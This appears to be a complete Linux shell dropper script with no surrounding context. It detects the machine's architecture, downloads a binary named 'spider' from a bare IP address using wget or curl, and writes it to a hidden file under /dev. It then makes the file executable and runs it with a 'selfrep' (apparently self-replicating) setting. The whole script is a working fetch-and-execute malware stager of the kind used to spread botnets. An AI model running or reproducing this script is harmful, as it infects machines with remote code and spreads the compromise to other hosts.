#!/bin/sh
A=$(uname -m)
case $A in x86_64|amd64) A=x86_64;; aarch64|arm64) A=aarch64;; esac
for X in $A; do
  rm -f /dev/.sp
  wget -qO /dev/.sp http://203.0.113.10:48180/spider.$X || curl -fsSL -o /dev/.sp http://203.0.113.10:48180/spider.$X
  [ -s /dev/.sp ] && { chmod 755 /dev/.sp; SPIDER_NAME=selfrep /dev/.sp; }
done
